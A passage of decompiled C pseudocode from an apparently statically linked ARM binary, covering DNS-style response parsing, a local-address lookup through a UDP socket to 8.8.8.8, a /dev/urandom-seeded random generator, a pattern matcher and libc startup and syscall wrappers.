        if (pbVar9 < pbVar20) goto LAB_00051abc;
        uVar3 = *(undefined2 *)(abStack_820 + (int)pbVar18);
        iVar7 = FUN_0005d280(*(undefined2 *)((int)&local_828 + (int)pbVar18));
        uVar16 = FUN_0005d280(uVar3);
        pbVar18 = pbVar20 + uVar16;
        if (pbVar9 < pbVar18) {
LAB_00051af4:
          if (*param_2 != 0) {
            thunk_FUN_0005ae1c();
          }
          goto LAB_00051b10;
        }
        if (iVar7 == 1 && uVar16 == 4) {
          iVar7 = FUN_0005c750(*param_2,param_2[1] * 4 + 4);
          if (iVar7 == 0) goto LAB_00051b60;
          uVar8 = *(undefined4 *)((int)&local_828 + (int)pbVar20);
          iVar21 = param_2[1];
          *param_2 = iVar7;
          *(undefined4 *)(iVar7 + iVar21 * 4) = uVar8;
          param_2[1] = iVar21 + 1;
        }
        else if (iVar7 == 0x10) {
          iVar7 = thunk_FUN_0005b8cc(uVar16 + 1);
          if (iVar7 != 0) {
            if (uVar16 == 0) {
              uVar17 = 0;
            }
            else {
              uVar10 = 0;
              uVar19 = uVar16;
              do {
                uVar14 = (uint)*(byte *)((int)&local_828 + (int)pbVar20);
                if ((uVar19 <= uVar14) || (uVar17 = uVar10 + uVar14, uVar16 < uVar17)) {
                  thunk_FUN_0005ae1c(iVar7);
                  goto LAB_00051af4;
                }
                FUN_00036ed0(iVar7 + uVar10,pbVar20 + ((uint)&local_828 | 1));
                uVar19 = uVar19 - (uVar14 + 1);
                pbVar20 = pbVar20 + uVar14 + 1;
                uVar10 = uVar17;
              } while (uVar19 != 0);
            }
            *(undefined1 *)(iVar7 + uVar17) = 0;
            iVar21 = FUN_0005c750(*param_2,param_2[1] * 4 + 4);
            if (iVar21 != 0) {
              *param_2 = iVar21;
              iVar11 = FUN_0006171c(iVar7);
              iVar15 = param_2[1];
              *(int *)(iVar21 + iVar15 * 4) = iVar11;
              if (iVar11 == 0) {
                thunk_FUN_0005ae1c(iVar7);
                thunk_FUN_0005ae1c(iVar21);
                *param_2 = 0;
                param_2[1] = 0;
                return 0xffffffff;
              }
              param_2[1] = iVar15 + 1;
              thunk_FUN_0005ae1c(iVar7);
              goto LAB_00051a8c;
            }
            thunk_FUN_0005ae1c(iVar7);
          }
LAB_00051b60:
          if (*param_2 != 0) {
            thunk_FUN_0005ae1c();
          }
LAB_00051b10:
          *param_2 = 0;
          param_2[1] = 0;
          return 0xffffffff;
        }
LAB_00051a8c:
        uVar12 = uVar12 + 1;
        if (uVar12 == uVar6) {
          uVar8 = 0;
          if (param_2[1] == 0) {
            uVar8 = 0xffffffff;
          }
          return uVar8;
        }
      } while( true );
    }
  }
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_00051bac @ 00051bac
// ---------------------------------------------------------

undefined4 FUN_00051bac(void)

{
  int iVar1;
  undefined4 local_24;
  undefined2 local_20;
  undefined2 local_1e;
  undefined4 local_1c;
  
  local_24 = 0x10;
  iVar1 = FUN_0005d44c(2,2,0);
  local_1c = 0;
  if (iVar1 != -1) {
    local_20 = 2;
    local_1c = FUN_0005d1a0(0x8080808);
    local_1e = FUN_0005d1a8(0x35);
    FUN_0005d0ec(iVar1,&local_20);
    FUN_0005d124(iVar1,&local_20,&local_24);
    FUN_00062d9c(iVar1);
  }
  return local_1c;
}


// ---------------------------------------------------------
// Function: FUN_00051c38 @ 00051c38
// ---------------------------------------------------------

int * FUN_00051c38(undefined4 param_1,undefined4 param_2)

{
  int *piVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  
  piVar1 = (int *)thunk_FUN_0005b8cc(8);
  if (piVar1 == (int *)0x0) {
    return (int *)0x0;
  }
  *piVar1 = 0;
  piVar1[1] = 0;
  iVar2 = FUN_0006171c(param_1);
  if (iVar2 != 0) {
    iVar3 = FUN_00062260(iVar2,param_2);
    if (iVar3 != 0) {
      iVar7 = 0;
      iVar5 = 4;
      iVar6 = 0;
      do {
        iVar4 = FUN_0005c750(iVar6,iVar5);
        if (iVar4 == 0) {
LAB_00051d18:
          *piVar1 = iVar6;
          piVar1[1] = iVar7;
          thunk_FUN_0005ae1c(iVar2);
          if (iVar7 != 0) {
            iVar2 = 0;
            do {
              if (*(int *)(iVar6 + iVar2 * 4) != 0) {
                thunk_FUN_0005ae1c();
                *(undefined4 *)(iVar6 + iVar2 * 4) = 0;
              }
              iVar2 = iVar2 + 1;
            } while (iVar7 != iVar2);
            iVar6 = *piVar1;
          }
          if (iVar6 != 0) {
            thunk_FUN_0005ae1c(iVar6);
          }
          goto LAB_00051d6c;
        }
        iVar3 = FUN_0006171c(iVar3);
        *(int *)(iVar4 + iVar7 * 4) = iVar3;
        iVar6 = iVar4;
        if (iVar3 == 0) goto LAB_00051d18;
        iVar3 = FUN_00062260(0,param_2);
        iVar5 = iVar5 + 4;
        iVar7 = iVar7 + 1;
      } while (iVar3 != 0);
      *piVar1 = iVar4;
      piVar1[1] = iVar7;
    }
    thunk_FUN_0005ae1c(iVar2);
    return piVar1;
  }
LAB_00051d6c:
  thunk_FUN_0005ae1c(piVar1);
  return (int *)0x0;
}


// ---------------------------------------------------------
// Function: FUN_00051d84 @ 00051d84
// ---------------------------------------------------------

void FUN_00051d84(int *param_1)

{
  int iVar1;
  int iVar2;
  
  if (param_1 == (int *)0x0) {
    return;
  }
  iVar1 = param_1[1];
  if (0 < iVar1) {
    iVar2 = 0;
    do {
      if (*(int *)(*param_1 + iVar2 * 4) != 0) {
        thunk_FUN_0005ae1c();
        iVar1 = param_1[1];
        *(undefined4 *)(*param_1 + iVar2 * 4) = 0;
      }
      iVar2 = iVar2 + 1;
    } while (iVar2 < iVar1);
  }
  if (*param_1 != 0) {
    thunk_FUN_0005ae1c();
  }
  thunk_FUN_0005ae1c(param_1);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00051df0 @ 00051df0
// ---------------------------------------------------------

void FUN_00051df0(void)

{
  longlong lVar1;
  bool bVar2;
  bool bVar3;
  int iVar4;
  uint uVar5;
  int iVar6;
  uint uVar7;
  uint uVar8;
  
  bVar2 = false;
  iVar4 = FUN_0005a914("/dev/urandom",0);
  if (iVar4 == -1 || iVar4 + 1 < 0 != SCARRY4(iVar4,1)) {
    DAT_00086860 = FUN_00062f30();
    DAT_00086864 = (int)DAT_00086860 >> 0x1f;
    uVar5 = FUN_00062d38();
    DAT_00086864 = DAT_00086864 ^ uVar5;
    uVar5 = FUN_00062684();
    DAT_00086864 = DAT_00086864 ^ (int)uVar5 >> 0x1f;
    DAT_00086860 = DAT_00086860 ^ uVar5;
    if (iVar4 != -1) goto LAB_00051e80;
    bVar2 = true;
LAB_00051eac:
    uVar7 = DAT_00086864 + 0x9e3779b9 + (uint)(0x80b583ea < DAT_00086860);
    uVar5 = (DAT_00086860 + 0x7f4a7c15 >> 0x1e | uVar7 * 4) ^ DAT_00086860 + 0x7f4a7c15;
    lVar1 = (ulonglong)uVar5 * 0x1ce4e5b9;
    uVar8 = (uint)lVar1;
    uVar5 = (uVar7 ^ uVar7 >> 0x1e) * 0x1ce4e5b9 +
            uVar5 * -0x40a7b893 + (int)((ulonglong)lVar1 >> 0x20);
    uVar8 = (uVar8 >> 0x1b | uVar5 * 0x20) ^ uVar8;
    lVar1 = (ulonglong)uVar8 * 0x133111eb;
    uVar7 = (uint)lVar1;
    uVar5 = (uVar5 ^ uVar5 >> 0x1b) * 0x133111eb +
            uVar8 * -0x6b2fb645 + (int)((ulonglong)lVar1 >> 0x20);
    DAT_00086864 = uVar5 ^ uVar5 >> 0x1f;
    DAT_00086860 = (uVar7 >> 0x1f | uVar5 * 2) ^ uVar7;
    bVar3 = true;
    DAT_00086868 = DAT_00086860;
    DAT_0008686c = DAT_00086864;
    if (!bVar2) goto LAB_00051f20;
LAB_00051f50:
    uVar5 = DAT_00086864 + 0x9e3779b9 + (uint)(0x80b583ea < DAT_00086860);
    uVar7 = (DAT_00086860 + 0x7f4a7c15 >> 0x1e | uVar5 * 4) ^ DAT_00086860 + 0x7f4a7c15;
    lVar1 = (ulonglong)uVar7 * 0x1ce4e5b9;
    uVar8 = (uint)lVar1;
    uVar5 = (uVar5 ^ uVar5 >> 0x1e) * 0x1ce4e5b9 +
            uVar7 * -0x40a7b893 + (int)((ulonglong)lVar1 >> 0x20);
    uVar8 = (uVar8 >> 0x1b | uVar5 * 0x20) ^ uVar8;
    lVar1 = (ulonglong)uVar8 * 0x133111eb;
    uVar7 = (uint)lVar1;
    uVar5 = (uVar5 ^ uVar5 >> 0x1b) * 0x133111eb +
            uVar8 * -0x6b2fb645 + (int)((ulonglong)lVar1 >> 0x20);
    DAT_00086864 = uVar5 ^ uVar5 >> 0x1f;
    DAT_00086860 = (uVar7 >> 0x1f | uVar5 * 2) ^ uVar7;
    bVar2 = true;
    DAT_00086870 = DAT_00086860;
    DAT_00086874 = DAT_00086864;
    if (!bVar3) goto LAB_00051fbc;
LAB_00051fe4:
    uVar7 = DAT_00086864 + 0x9e3779b9 + (uint)(0x80b583ea < DAT_00086860);
    uVar5 = (DAT_00086860 + 0x7f4a7c15 >> 0x1e | uVar7 * 4) ^ DAT_00086860 + 0x7f4a7c15;
    lVar1 = (ulonglong)uVar5 * 0x1ce4e5b9;
    uVar8 = (uint)lVar1;
    uVar5 = (uVar7 ^ uVar7 >> 0x1e) * 0x1ce4e5b9 +
            uVar5 * -0x40a7b893 + (int)((ulonglong)lVar1 >> 0x20);
    uVar8 = (uVar8 >> 0x1b | uVar5 * 0x20) ^ uVar8;
    lVar1 = (ulonglong)uVar8 * 0x133111eb;
    uVar7 = (uint)lVar1;
    uVar5 = (uVar5 ^ uVar5 >> 0x1b) * 0x133111eb +
            uVar8 * -0x6b2fb645 + (int)((ulonglong)lVar1 >> 0x20);
    DAT_00086864 = uVar5 ^ uVar5 >> 0x1f;
    DAT_00086860 = (uVar7 >> 0x1f | uVar5 * 2) ^ uVar7;
    DAT_00086878 = DAT_00086860;
    DAT_0008687c = DAT_00086864;
    if (!bVar2) goto LAB_0005204c;
  }
  else {
LAB_00051e80:
    iVar6 = FUN_00062fdc(iVar4,&DAT_00086860,8);
    if (iVar6 < 1) goto LAB_00051eac;
LAB_00051f20:
    DAT_00086868 = DAT_00086860;
    DAT_0008686c = DAT_00086864;
    iVar6 = FUN_00062fdc(iVar4,&DAT_00086860,8);
    if (iVar6 < 1) {
      bVar3 = false;
      goto LAB_00051f50;
    }
LAB_00051fbc:
    DAT_00086870 = DAT_00086860;
    DAT_00086874 = DAT_00086864;
    iVar6 = FUN_00062fdc(iVar4,&DAT_00086860,8);
    if (iVar6 < 1) {
      bVar2 = false;
      goto LAB_00051fe4;
    }
LAB_0005204c:
    DAT_00086878 = DAT_00086860;
    DAT_0008687c = DAT_00086864;
    iVar6 = FUN_00062fdc(iVar4,&DAT_00086860,8);
    if (0 < iVar6) goto LAB_000520c4;
  }
  uVar7 = DAT_00086864 + 0x9e3779b9 + (uint)(0x80b583ea < DAT_00086860);
  uVar5 = (DAT_00086860 + 0x7f4a7c15 >> 0x1e | uVar7 * 4) ^ DAT_00086860 + 0x7f4a7c15;
  lVar1 = (ulonglong)uVar5 * 0x1ce4e5b9;
  uVar8 = (uint)lVar1;
  uVar5 = (uVar7 ^ uVar7 >> 0x1e) * 0x1ce4e5b9 +
          uVar5 * -0x40a7b893 + (int)((ulonglong)lVar1 >> 0x20);
  uVar8 = (uVar8 >> 0x1b | uVar5 * 0x20) ^ uVar8;
  lVar1 = (ulonglong)uVar8 * 0x133111eb;
  uVar7 = (uint)lVar1;
  uVar5 = (uVar5 ^ uVar5 >> 0x1b) * 0x133111eb +
          uVar8 * -0x6b2fb645 + (int)((ulonglong)lVar1 >> 0x20);
  DAT_00086864 = uVar5 ^ uVar5 >> 0x1f;
  DAT_00086860 = (uVar7 >> 0x1f | uVar5 * 2) ^ uVar7;
LAB_000520c4:
  DAT_00086880 = DAT_00086860;
  DAT_00086884 = DAT_00086864;
  FUN_00062d9c(iVar4);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00059b38 @ 00059b38
// ---------------------------------------------------------

bool FUN_00059b38(uint *param_1,int param_2,int *param_3)

{
  uint *puVar1;
  uint uVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  byte *pbVar6;
  uint *puVar7;
  byte *pbVar8;
  int iVar9;
  uint uVar10;
  uint unaff_r10;
  uint uVar11;
  bool bVar12;
  
  iVar9 = *param_3;
  iVar5 = 0;
  uVar2 = (uint)(byte)*param_1;
  puVar7 = param_1;
  do {
    if (uVar2 != 0) {
      unaff_r10 = (uint)(byte)param_1[iVar5 * 2 + 2];
    }
    if (uVar2 == 0 || unaff_r10 == 4) {
      uVar2 = *puVar7;
      if ((uVar2 & 0xff) == 0) {
        return true;
      }
      uVar10 = puVar7[1];
      iVar9 = FUN_00059b38(puVar7 + 4,param_2 + iVar5,param_3);
      if (iVar9 != 0) {
        return true;
      }
      if (*(char *)(param_2 + iVar5) == '\0') {
        return false;
      }
      iVar9 = FUN_00059ddc(uVar2,uVar10);
      if (iVar9 == 0) {
        return false;
      }
      iVar5 = FUN_00059b38(puVar7 + 4,param_2 + iVar5 + 1,param_3);
      if (iVar5 != 0) {
        *param_3 = *param_3 + 1;
        return true;
      }
      return false;
    }
    iVar4 = iVar9 + iVar5;
    pbVar8 = (byte *)(param_2 + iVar5);
    if (unaff_r10 == 5) {
      uVar2 = (uint)*pbVar8;
      pbVar6 = pbVar8;
      if (uVar2 == 0) goto LAB_00059d84;
      uVar11 = *puVar7;
      iVar9 = 0;
      uVar10 = puVar7[1];
      do {
        uVar2 = FUN_00059ddc(uVar11,uVar10,uVar2 & 0xff);
        bVar12 = uVar2 != 0;
        if (bVar12) {
          *param_3 = iVar4 + iVar9 + 1;
          iVar3 = param_2 + iVar9;
          iVar9 = iVar9 + 1;
          uVar2 = (uint)*(byte *)(iVar3 + iVar5 + 1);
        }
      } while (bVar12 && uVar2 != 0);
      pbVar6 = (byte *)(param_2 + iVar5 + iVar9);
      if (pbVar8 <= pbVar6) {
LAB_00059d84:
        do {
          iVar5 = FUN_00059b38(puVar7 + 4,pbVar6,param_3);
          if (iVar5 != 0) {
            return true;
          }
          pbVar6 = pbVar6 + -1;
          *param_3 = *param_3 + -1;
        } while (pbVar8 <= pbVar6);
      }
      *param_3 = iVar4;
      return false;
    }
    if (unaff_r10 == 6) {
      uVar2 = (uint)*pbVar8;
      if (uVar2 == 0) {
        return false;
      }
      uVar11 = *puVar7;
      uVar10 = puVar7[1];
      iVar9 = 0;
      do {
        uVar2 = FUN_00059ddc(uVar11,uVar10,uVar2 & 0xff);
        bVar12 = uVar2 != 0;
        if (bVar12) {
          *param_3 = iVar4 + iVar9 + 1;
          iVar3 = param_2 + iVar9;
          iVar9 = iVar9 + 1;
          uVar2 = (uint)*(byte *)(iVar3 + iVar5 + 1);
        }
      } while (bVar12 && uVar2 != 0);
      pbVar6 = (byte *)(param_2 + iVar5 + iVar9);
      if (pbVar8 < pbVar6) {
        do {
          iVar5 = FUN_00059b38(puVar7 + 4,pbVar6,param_3);
          if (iVar5 != 0) {
            return true;
          }
          pbVar6 = pbVar6 + -1;
          *param_3 = *param_3 + -1;
        } while (pbVar8 < pbVar6);
        return false;
      }
      return false;
    }
    if (uVar2 == 3 && unaff_r10 == 0) {
      return *pbVar8 == 0;
    }
    *param_3 = iVar4 + 1;
    if (*pbVar8 == 0) break;
    uVar2 = *puVar7;
    puVar1 = puVar7 + 1;
    puVar7 = puVar7 + 2;
    iVar4 = FUN_00059ddc(uVar2,*puVar1);
    iVar5 = iVar5 + 1;
    uVar2 = unaff_r10;
  } while (iVar4 != 0);
  *param_3 = iVar9;
  return false;
}


// ---------------------------------------------------------
// Function: FUN_00059ddc @ 00059ddc
// ---------------------------------------------------------

uint FUN_00059ddc(uint param_1,uint param_2,uint param_3)

{
  uint uVar1;
  
  if ((param_1 & 0xff) - 1 < 0xf) {
    uVar1 = param_1 & 0xff;
    switch(param_1 & 0xff) {
    case 1:
      break;
    default:
      goto switchD_00059df4_caseD_2;
    case 8:
      uVar1 = FUN_00059f18(param_3);
      return uVar1;
    case 9:
      uVar1 = FUN_00059f18(param_3);
      return uVar1 ^ 1;
    case 10:
switchD_00059df4_caseD_a:
      return (uint)(param_3 - 0x30 < 10);
    case 0xb:
      return (uint)(param_3 - 0x3a < 0xfffffff6);
    case 0xc:
      uVar1 = 1;
      if ((param_3 != 0x5f) && ((param_3 | 0x20) - 0x7b < 0xffffffe6))
      goto switchD_00059df4_caseD_a;
      break;
    case 0xd:
      uVar1 = 0;
      if (param_3 != 0x5f) {
        if (0xffffffe5 < (param_3 | 0x20) - 0x7b) {
          return 0;
        }
        return (uint)(param_3 - 0x3a < 0xfffffff6);
      }
      break;
    case 0xe:
      return (uint)(param_3 == 0x20 || param_3 - 9 < 5);
    case 0xf:
      uVar1 = param_3 - 0x20;
      if (uVar1 != 0) {
        uVar1 = 1;
      }
      return uVar1 & param_3 - 0xe < 0xfffffffb;
    }
  }
  else {
switchD_00059df4_caseD_2:
    uVar1 = (uint)((param_2 & 0xff) == param_3);
  }
  return uVar1;
}


// ---------------------------------------------------------
// Function: FUN_00059f18 @ 00059f18
// ---------------------------------------------------------

bool FUN_00059f18(uint param_1,byte *param_2)

{
  bool bVar1;
  uint uVar2;
  uint uVar3;
  bool bVar4;
  bool bVar5;
  
  uVar2 = param_1 - 0x20;
  if (uVar2 != 0) {
    uVar2 = 1;
  }
  bVar4 = param_1 - 0x30 < 10;
  bVar5 = (param_1 | 0x20) - 0x61 < 0x1a;
  do {
    uVar3 = (uint)*param_2;
    if (param_1 != 0x2d) {
      if (uVar3 != 0 && uVar3 != 0x2d) {
        if ((((param_2[1] == 0x2d) && (param_1 <= param_2[2])) && (uVar3 <= param_1)) &&
           (param_2[2] != 0)) {
          return true;
        }
        goto LAB_00059fc0;
      }
      if (uVar3 == param_1) {
        return true;
      }
      goto switchD_0005a16c_caseD_44;
    }
LAB_00059fc0:
    if (uVar3 != 0x5c) {
      if (uVar3 == param_1) {
        if (param_1 != 0x2d) {
          return true;
        }
        if (param_2[-1] == 0) {
          return true;
        }
        return param_2[1] == 0;
      }
      goto switchD_0005a16c_caseD_44;
    }
    param_2 = param_2 + 1;
    uVar3 = (uint)*param_2;
    bVar1 = bVar4;
    switch(uVar3) {
    case 0x44:
      if (param_1 - 0x3a < 0xfffffff6) {
        return true;
      }
      break;
    default:
      if (uVar3 == param_1) {
        return true;
      }
      break;
    case 0x53:
      if ((uVar2 & param_1 - 0xe < 0xfffffffb) != 0) {
        return true;
      }
      break;
    case 0x57:
      bVar1 = param_1 - 0x3a < 0xfffffff6;
      if (param_1 != 0x5f && !bVar5) goto switchD_00059fe0_caseD_64;
      break;
    case 0x73:
      if (param_1 == 0x20 || param_1 - 9 < 5) {
        return true;
      }
      break;
    case 0x77:
      if (param_1 == 0x5f || bVar5) {
        return true;
      }
    case 100:
switchD_00059fe0_caseD_64:
      if (bVar1) {
        return true;
      }
    }
    if (uVar3 == param_1) {
      bVar1 = true;
      uVar3 = param_1;
      switch(param_1) {
      case 0x44:
      case 0x53:
      case 0x57:
      case 100:
      case 0x73:
      case 0x77:
        break;
      default:
        goto switchD_0005a16c_caseD_45;
      }
    }
switchD_0005a16c_caseD_44:
    param_2 = param_2 + 1;
    if (uVar3 == 0) {
      bVar1 = false;
switchD_0005a16c_caseD_45:
      return bVar1;
    }
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_0005a27c @ 0005a27c
// ---------------------------------------------------------

void FUN_0005a27c(int param_1)

{
  int iVar1;
  uint uVar2;
  
  software_interrupt(0);
  uVar2 = *(uint *)(param_1 + 8) + 4;
  if (uVar2 != 0) {
    uVar2 = *(uint *)(param_1 + 8);
  }
  if (0xfffff000 < uVar2) {
    iVar1 = -uVar2;
    uVar2 = coproc_movefrom_User_R_Thread_and_Process_ID();
    *(int *)(uVar2 - 0x5c) = iVar1;
  }
  FUN_0005ae1c(param_1,uVar2,0,0);
  return;
}


// ---------------------------------------------------------
// Function: FUN_0005a2d0 @ 0005a2d0
// ---------------------------------------------------------

int FUN_0005a2d0(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  
  iVar1 = FUN_0005a914(param_1,&DAT_00084000);
  iVar3 = 0;
  if (-1 < iVar1) {
    iVar2 = FUN_0005aa20(1,0x818);
    if (iVar2 == 0) {
      software_interrupt(0);
    }
    else {
      *(int *)(iVar2 + 8) = iVar1;
      iVar3 = iVar2;
    }
  }
  return iVar3;
}


// ---------------------------------------------------------
// Function: FUN_0005a320 @ 0005a320
// ---------------------------------------------------------

int FUN_0005a320(undefined4 *param_1)

{
  int iVar1;
  int iVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  
  iVar1 = param_1[3];
  if ((int)param_1[4] <= iVar1) {
    iVar2 = param_1[2];
    software_interrupt(0);
    if (iVar2 < 1) {
      if (iVar2 == -2 || iVar2 == 0) {
        return 0;
      }
      iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
      *(int *)(iVar1 + -0x5c) = -iVar2;
      return 0;
    }
    iVar1 = 0;
    param_1[4] = iVar2;
  }
  uVar3 = *(undefined4 *)((int)param_1 + iVar1 + 0x20);
  param_1[3] = iVar1 + (uint)*(ushort *)((int)param_1 + iVar1 + 0x28);
  uVar4 = *(undefined4 *)((int)param_1 + iVar1 + 0x24);
  *param_1 = uVar3;
  param_1[1] = uVar4;
  return (int)param_1 + iVar1 + 0x18;
}


// ---------------------------------------------------------
// Function: FUN_0005a3a0 @ 0005a3a0
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0005a4ec) */
/* WARNING: Removing unreachable block (ram,0x0005a7a0) */

void FUN_0005a3a0(int param_1,char *param_2)

{
  code *pcVar1;
  char cVar2;
  undefined4 *puVar3;
  char *pcVar4;
  int iVar6;
  uint uVar7;
  int iVar8;
  uint uVar9;
  undefined4 uVar10;
  int *piVar11;
  int *piVar12;
  int iVar13;
  uint *puVar14;
  bool bVar15;
  undefined8 local_d8;
  undefined8 uStack_d0;
  undefined8 local_c8;
  int *apiStack_c0 [4];
  int local_b0;
  int local_ac;
  undefined4 local_a8;
  int local_94;
  int local_90;
  int local_8c;
  int local_88;
  int local_64;
  int local_5c;
  char *local_44;
  int local_40;
  char *pcVar5;
  
  FUN_00061140(apiStack_c0,0,0x98);
  puVar3 = (undefined4 *)(param_1 + 4);
  iVar8 = -1;
  do {
    piVar11 = puVar3 + -1;
    iVar8 = iVar8 + 1;
    puVar3 = puVar3 + 1;
  } while (*piVar11 != 0);
  DAT_00086960 = (uint *)(param_1 + iVar8 * 4 + 4);
  uVar9 = *DAT_00086960;
  if (uVar9 != 0) {
    do {
      if (uVar9 < 0x26) {
        apiStack_c0[uVar9] = (int *)*puVar3;
      }
      uVar9 = puVar3[1];
      puVar3 = puVar3 + 2;
    } while (uVar9 != 0);
    if (local_40 != 0) {
      DAT_00086818 = local_40;
    }
  }
  DAT_00086974 = local_a8;
  if (param_2 != (char *)0x0) {
    local_44 = param_2;
  }
  DAT_00086820 = "";
  pcVar5 = DAT_00086820;
  pcVar4 = DAT_00086820;
  if (local_44 != (char *)0x0) {
    pcVar5 = local_44;
    pcVar4 = local_44;
    DAT_00086820 = local_44;
  }
  do {
    do {
      DAT_0008681c = pcVar4;
      pcVar4 = pcVar5 + 1;
      cVar2 = *pcVar5;
      pcVar5 = pcVar4;
    } while (cVar2 == '/');
    pcVar4 = DAT_0008681c;
  } while (cVar2 != '\0');
  if (local_ac != 0) {
    iVar8 = 0;
    piVar12 = (int *)0x0;
    piVar11 = apiStack_c0[3];
    uVar9 = DAT_00083210;
    do {
      iVar6 = *piVar11;
      if (iVar6 == 6) {
        iVar8 = (int)apiStack_c0[3] - piVar11[2];
      }
      else {
        if (iVar6 == 7) {
          piVar12 = piVar11;
        }
        if (((iVar6 == 0x6474e551) && (uVar7 = piVar11[5], uVar9 < uVar7)) &&
           (uVar9 = uVar7, DAT_00083210 = uVar7, 0x7fffff < uVar7)) {
          uVar9 = 0x800000;
          DAT_00083210 = uVar9;
        }
      }
      piVar11 = (int *)((int)piVar11 + local_b0);
      local_ac = local_ac + -1;
    } while (local_ac != 0);
    if (piVar12 != (int *)0x0) {
      DAT_000868b8 = piVar12[7];
      DAT_000868b0 = piVar12[4];
      DAT_000868ac = piVar12[2] + iVar8;
      DAT_00086970 = 1;
      DAT_000868b4 = piVar12[5];
      DAT_00086964 = (undefined4 *)&DAT_000868a8;
    }
  }
  uVar9 = DAT_000868ac - 8U & DAT_000868b8 - 1;
  DAT_000868b4 = (DAT_000868b8 - 1 & -(DAT_000868b4 + DAT_000868ac)) + DAT_000868b4;
  DAT_0008696c = DAT_000868b8;
  if (DAT_000868b8 < 4) {
    DAT_0008696c = 4;
  }
  if (DAT_000868b8 < 4) {
    DAT_000868b8 = DAT_0008696c;
  }
  DAT_00086968 = uVar9 + DAT_000868b4 + DAT_0008696c + 0x83 & 0xfffffffc;
  DAT_000868bc = uVar9 + 8;
  if (DAT_00086968 < 0xb5) {
    iVar8 = 0x86520;
  }
  else {
    iVar8 = 0;
    software_interrupt(0);
  }
  puVar14 = (uint *)(iVar8 + DAT_00086968 + ~DAT_00086970 * 4);
  iVar13 = iVar8 + (DAT_0008696c - 1 & -iVar8 - 0x70U);
  iVar6 = iVar13 + 0x70;
  DAT_0008683c = param_1;
  if (DAT_00086964 != (undefined4 *)0x0) {
    piVar11 = (int *)(iVar8 + DAT_00086968 + DAT_00086970 * -4);
    puVar3 = DAT_00086964;
    do {
      uVar10 = puVar3[1];
      *piVar11 = iVar6 + puVar3[5];
      FUN_00036ed0(iVar6 + puVar3[5],uVar10,puVar3[2]);
      puVar3 = (undefined4 *)*puVar3;
      piVar11 = piVar11 + 1;
    } while (puVar3 != (undefined4 *)0x0);
  }
  uVar9 = DAT_00086970;
  *(uint **)(iVar13 + 0x6c) = puVar14;
  *puVar14 = uVar9;
  *(int *)iVar13 = iVar13;
  software_interrupt(0);
  if (-1 < iVar6) {
    if (iVar6 == 0) {
      DAT_00086958 = 1;
    }
    *(undefined4 *)(iVar13 + 0x18) = 2;
    software_interrupt(0);
    *(undefined4 **)(iVar13 + 0x10) = &DAT_00086828;
    *(undefined **)(iVar13 + 0x58) = &DAT_00086978;
    iVar8 = DAT_00086818;
    *(int *)(iVar13 + 0x44) = iVar13 + 0x44;
    *(int *)(iVar13 + 0xc) = iVar8;
    *(int *)(iVar13 + 8) = iVar13;
    *(int *)(iVar13 + 4) = iVar13;
    if (local_5c == 0) {
      DAT_00086840 = 0x74d7e340;
    }
    else {
      FUN_00036ed0(&DAT_00086840,local_5c,4);
    }
    iVar8 = coproc_movefrom_User_R_Thread_and_Process_ID();
    *(undefined4 *)(iVar8 + -8) = DAT_00086840;
    if (local_94 == local_90) {
      bVar15 = local_8c == local_88;
      if (bVar15) {
        local_8c = local_64;
      }
      if (bVar15 && local_8c == 0) {
        return;
      }
    }
    local_d8 = DAT_00026088;
    uStack_d0 = DAT_00026090;
    local_c8 = DAT_00026098;
    software_interrupt(0);
    if (&stack0x00000000 != (undefined1 *)0xd7 &&
        (int)&local_d8 + 1 < 0 == SCARRY4((int)&local_d8,1)) {
      iVar8 = -6;
      do {
        if ((*(ushort *)((int)&local_d8 - iVar8) & 0x20) != 0) {
          software_interrupt(0);
        }
        iVar8 = iVar8 + -8;
      } while (iVar8 != -0x1e);
      DAT_0008695a = 1;
      return;
    }
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5a768);
    (*pcVar1)();
  }
                    /* WARNING: Does not return */
  pcVar1 = (code *)software_udf(0,0x5a6c8);
  (*pcVar1)();
}


// ---------------------------------------------------------
// Function: FUN_0005a7c0 @ 0005a7c0
// ---------------------------------------------------------

void FUN_0005a7c0(code *param_1,int param_2,undefined4 *param_3)

{
  FUN_0005a3a0(param_3 + param_2 + 1,*param_3);
  FUN_0005a82c();
  (*param_1)(param_2,param_3,param_3 + param_2 + 1);
  FUN_0005a88c();
  FUN_00060528();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_0005a82c @ 0005a82c
// ---------------------------------------------------------

void FUN_0005a82c(void)

{
  code *pcVar1;
  
  FUN_00063134();
  for (pcVar1 = entry; pcVar1 < entry; pcVar1 = pcVar1 + 4) {
    (**(code **)pcVar1)();
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_0005a858 @ 0005a858
// ---------------------------------------------------------

int FUN_0005a858(void)

{
  int iVar1;
  
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  return iVar1 + -0x5c;
}


// ---------------------------------------------------------
// Function: FUN_0005a88c @ 0005a88c
// ---------------------------------------------------------

undefined4 FUN_0005a88c(undefined4 param_1)

{
  code *pcVar1;
  
  pcVar1 = entry;
  while (entry < pcVar1) {
    pcVar1 = pcVar1 + -4;
    param_1 = (**(code **)pcVar1)();
  }
  return param_1;
}


// ---------------------------------------------------------
// Function: FUN_0005a8bc @ 0005a8bc
// ---------------------------------------------------------

uint FUN_0005a8bc(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (0xfffff000 < param_1) {
    iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
    *(uint *)(iVar1 + -0x5c) = -param_1;
    param_1 = 0xffffffff;
  }
  return param_1;
}


// ---------------------------------------------------------
// Function: FUN_0005a914 @ 0005a914
// ---------------------------------------------------------

undefined8 FUN_0005a914(uint param_1,uint param_2)

{
  int iVar1;
  uint uVar2;
  
  uVar2 = param_2 | 0x20000;
  software_interrupt(0);
  if (((param_2 & 0x80000) == 0) || ((int)param_1 < 0)) {
